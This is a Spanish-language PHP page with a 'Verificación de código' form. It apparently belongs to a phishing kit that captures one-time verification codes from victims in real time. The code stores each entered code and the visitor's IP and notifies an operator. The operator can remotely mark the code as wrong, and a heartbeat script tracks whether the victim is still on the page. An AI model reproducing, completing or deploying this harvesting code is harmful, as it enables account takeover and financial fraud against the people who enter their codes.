<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En código',
        'destino' => 'codigo',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$errorCodigo = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'codigo_err')
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $codigoIngresado = trim((string)($_POST['codigo'] ?? ''));

    if ($codigoIngresado === '') {
        $errorCodigo = true;
    } else {
        $s['codigo'] = $codigoIngresado;
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔢 Código enviado por el usuario',
            'Nuevo código recibido',
            'carga'
        );

        header('Location: carga.php?sid=' . urlencode($sid));
        exit;
    }
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$actionUrl = 'codigo.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Verificación de código</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    html, body {
      margin: 0;
      padding: 0;
      min-height: 100%;
      background-color: #121212 !important;
      color: #ffffff !important;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col justify-center items-center px-4 py-8">
  <main class="w-full max-w-[420px] rounded-2xl bg-[#18181b] border border-[#26262b] px-5 py-7 sm:px-7 sm:py-8 shadow-2xl">
    <header class="text-center mb-6">
      <h1 class="text-xl font-semibold text-white mb-1.5">Verificación de código</h1>
      <p class="text-sm text-[#9ca3af]">Escribe el código recibido para continuar.</p>
    </header>

    <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" class="space-y-4" method="POST" novalidate>
      <input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>

      <div>
        <label class="block text-xs text-[#9ca3af] mb-1.5" for="codigoInput">Código</label>
        <input
          autocomplete="one-time-code"
          class="w-full h-[50px] px-4 rounded-xl bg-[#222225] border border-[#2f2f35] text-white text-[15px] placeholder-[#9ca3af] focus:outline-none focus:border-[#0088E8]"
          id="codigoInput"
          name="codigo"
          placeholder="Ingresa el código"
          required
          type="text"
        />
      </div>

      <p class="text-xs text-red-400 <?php echo $errorCodigo ? '' : 'hidden'; ?>">
        Código inválido o vacío. Inténtalo de nuevo.
      </p>

      <button
        class="w-full h-[48px] rounded-full bg-[#0088E8] hover:bg-[#0077CC] text-white text-[15px] font-medium transition-all cursor-pointer"
        type="submit"
      >
        Confirmar código
      </button>
    </form>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body>
</html>